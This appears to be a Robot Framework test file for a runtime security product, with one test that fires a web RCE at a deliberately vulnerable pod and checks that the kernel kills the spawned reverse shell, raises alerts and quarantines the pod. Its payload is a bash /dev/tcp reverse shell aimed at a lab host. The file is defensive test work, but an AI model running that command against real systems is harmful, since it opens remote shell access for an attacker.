*** Settings ***
Documentation     Reverse shell scenarios (dev split).
Library           AriGuard.Agent
Library           AriGuard.ClickHouse
Library           AriGuard.Response

*** Variables ***
${SINK}           sink.lab.svc

*** Test Cases ***
RS-01 Reverse shell from web RCE is killed in kernel
    [Documentation]    A web app RCE spawns bash with a /dev/tcp reverse shell. The kernel kills it
    ...                before exec and the pod is quarantined.
    [Tags]    T1059.004    split:dev    safety:ci    repeat:nightly=5,release=20
    ${run}=    Start Run    env=pod    needs=lsm_bpf
    Deploy Workload    tests/testbed/app/vuln-root.yaml
    Run Via HTTP    svc/vuln-root    bash -i >& /dev/tcp/${SINK}/4444 0>&1
    Event Should Exist    network_activity    dst_port=4444    comm=bash    within=B1
    FSM Should Reach    reverse-shell    compromised    enforced=${TRUE}    within=B0
    Alert Should Exist    sigma    web-app-spawns-shell    within=B2
    Payload Marker Should Be Absent
    Pod Should Be Quarantined    egress_probe=fails
